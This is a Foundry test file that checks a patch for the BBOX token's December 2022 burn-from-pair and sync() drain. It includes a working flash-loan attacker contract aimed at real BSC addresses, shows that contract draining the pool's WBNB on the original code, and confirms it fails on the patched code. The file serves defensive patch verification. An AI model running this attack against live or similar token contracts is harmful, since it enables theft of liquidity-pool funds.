// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the BBOX (Dec 2022) burn-from-pair + sync() drain.
//
// The fix (patch/fix.diff): BBOXToken._transfer() no longer burns `pairAmount` out of the
// LP pair's balance and no longer calls pair.sync(). The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/BBOXToken.sol) compiled with
// the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2022-12-BBOX_exp --match-path test/BBOX_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IBBOX is IERC20Like {
    function pairAmount() external view returns (uint256);
    function uniswapV2Pair() external view returns (address);
}

interface IPair {
    function getReserves() external view returns (uint112, uint112, uint32);
}

interface IDVM {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
}

interface IRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

IBBOX constant BBOX = IBBOX(0x5DfC7f3EbBB9Cbfe89bc3FB70f750Ee229a59F8c);
IERC20Like constant WBNB = IERC20Like(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IRouter constant ROUTER = IRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
address constant DODO = 0x0fe261aeE0d1C4DFdDee4102E82Dd425999065F4;
address constant PAIR = 0x7a2D2Ec352Ae6d5E4b5D74918D594E2a0a80B348;

/// Same helper as test/BBOX_exp.sol: forwards its BBOX with a plain transfer.
contract TransferBBOXHelp {
    function transferBBOX() external {
        BBOX.transfer(msg.sender, BBOX.balanceOf(address(this)));
    }
}

/// The DeFiHackLabs attack from test/BBOX_exp.sol (inline in its ContractTest), moved into
/// its own contract so it can run against both versions. Calls and constants unchanged.
contract BBOXAttacker {
    uint256 flashLoanAmount;
    address helper;

    function run() external {
        WBNB.approve(address(ROUTER), type(uint256).max);
        BBOX.approve(address(ROUTER), type(uint256).max);
        helper = address(new TransferBBOXHelp());
        flashLoanAmount = WBNB.balanceOf(DODO);
        IDVM(DODO).flashLoan(flashLoanAmount, 0, address(this), new bytes(1));
    }

    function DPPFlashLoanCall(address, uint256, uint256, bytes calldata) external {
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(BBOX);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(1300 * 1e18, 0, path, helper, block.timestamp);
        TransferBBOXHelp(helper).transferBBOX();
        path[0] = address(BBOX);
        path[1] = address(WBNB);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            BBOX.balanceOf(address(this)) * 90 / 100, 0, path, address(this), block.timestamp
        );
        WBNB.transfer(DODO, flashLoanAmount);
    }
}

contract BBOXPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x5dfc7f3ebbb9cbfe89bc3fb70f750ee229a59f8c.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 23_106_506);
        vm.label(address(BBOX), "BBOXToken");
        vm.label(PAIR, "BBOX/WBNB pair");
    }

    function _applyPatch() internal {
        vm.etch(address(BBOX), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// The fork state already has code at this test's first CREATE address (the original
    /// PoC's helper), so the attacker is deployed with CREATE2 and a fixed salt.
    function _deployAttacker() internal returns (BBOXAttacker) {
        return new BBOXAttacker{salt: bytes32("bbox-patch")}();
    }

    function _reserves() internal view returns (uint256 rBBOX, uint256 rWBNB) {
        (uint112 r0, uint112 r1,) = IPair(PAIR).getReserves(); // token0 = BBOX, token1 = WBNB
        return (r0, r1);
    }

    /// Control: the unpatched token lets the attacker drain the pair's WBNB.
    function test_vulnerable_pairDrained() public {
        (, uint256 wbnbBefore) = _reserves();
        BBOXAttacker attacker = _deployAttacker();
        attacker.run();
        (, uint256 wbnbAfter) = _reserves();
        uint256 profit = WBNB.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB before", wbnbBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB after", wbnbAfter, 18);
        assertGt(profit, 38 ether, "vulnerable pair should be drained");
        assertLt(wbnbAfter, 3 ether, "pair WBNB reserve should collapse");
    }

    /// The patched token: the same attack cannot repay its flash loan; the pool is untouched.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (uint256 bboxBefore, uint256 wbnbBefore) = _reserves();
        uint256 dodoBefore = WBNB.balanceOf(DODO);
        BBOXAttacker attacker = _deployAttacker();
        vm.expectRevert(bytes(""));
        attacker.run();
        (uint256 bboxAfter, uint256 wbnbAfter) = _reserves();
        emit log_named_decimal_uint("patched: attacker WBNB", WBNB.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: pair WBNB after", wbnbAfter, 18);
        assertEq(WBNB.balanceOf(address(attacker)), 0, "attacker must not profit");
        assertEq(wbnbAfter, wbnbBefore, "pair keeps its WBNB");
        assertEq(bboxAfter, bboxBefore, "pair keeps its BBOX");
        assertEq(WBNB.balanceOf(DODO), dodoBefore, "flash-loan pool unchanged");
    }

    /// The attack's trigger state (pairAmount > 0 and below the pair's balance, after a large
    /// taxed buy): on the patched token a plain transfer leaves the pair's balance alone.
    function test_patched_transferLeavesPairAlone() public {
        _applyPatch();
        address user = makeAddr("user");
        address friend = makeAddr("friend");
        deal(address(WBNB), user, 1300 ether);

        vm.startPrank(user);
        WBNB.approve(address(ROUTER), type(uint256).max);
        BBOX.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(BBOX);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(1300 ether, 0, path, user, block.timestamp);
        vm.stopPrank();

        uint256 pairBBOX = BBOX.balanceOf(PAIR);
        uint256 pending = BBOX.pairAmount();
        emit log_named_decimal_uint("after buy: pairAmount", pending, 9);
        emit log_named_decimal_uint("after buy: pair BBOX balance", pairBBOX, 9);
        // This is the state that triggered the burn on the original code.
        assertGt(pending, 0);
        assertLt(pending, pairBBOX);

        uint256 userBBOX = BBOX.balanceOf(user);
        vm.prank(user);
        BBOX.transfer(friend, userBBOX);
        assertEq(BBOX.balanceOf(PAIR), pairBBOX, "plain transfer must not move the pair's BBOX");
        (uint256 rBBOX,) = _reserves();
        assertEq(rBBOX, pairBBOX, "reserves not re-synced");
        assertGt(BBOX.balanceOf(friend), 0, "friend received BBOX (minus the token's fee)");

        // The attack's last leg, without the burn: selling 90% back into the unchanged pool
        // returns less WBNB than the 1,300 the buy cost, so a flash loan could not be repaid.
        vm.startPrank(friend);
        BBOX.approve(address(ROUTER), type(uint256).max);
        path[0] = address(BBOX);
        path[1] = address(WBNB);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            BBOX.balanceOf(friend) * 90 / 100, 0, path, friend, block.timestamp
        );
        vm.stopPrank();
        emit log_named_decimal_uint("round trip: 1300 WBNB in, WBNB back", WBNB.balanceOf(friend), 18);
        assertLt(WBNB.balanceOf(friend), 1300 ether, "round trip loses WBNB");
    }

    /// The token still works for honest users: buy, wait out the sell cooldown, sell.
    function test_patched_buyAndSellStillWork() public {
        _applyPatch();
        address user = makeAddr("user");
        deal(address(WBNB), user, 1 ether);

        vm.startPrank(user);
        WBNB.approve(address(ROUTER), type(uint256).max);
        BBOX.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(BBOX);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(1 ether, 0, path, user, block.timestamp);
        uint256 bought = BBOX.balanceOf(user);
        assertGt(bought, 0, "buy delivers BBOX");

        vm.warp(block.timestamp + 21); // sellSwapTimeLimit = 20 s
        path[0] = address(BBOX);
        path[1] = address(WBNB);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            bought * 90 / 100, 0, path, user, block.timestamp
        );
        vm.stopPrank();

        uint256 back = WBNB.balanceOf(user);
        emit log_named_decimal_uint("honest buy 1 WBNB -> BBOX", bought, 9);
        emit log_named_decimal_uint("sell 90% back -> WBNB", back, 18);
        assertGt(back, 0.7 ether, "sell returns WBNB at the pool price minus fees");
        assertLt(back, 1 ether, "no free money");
    }
}
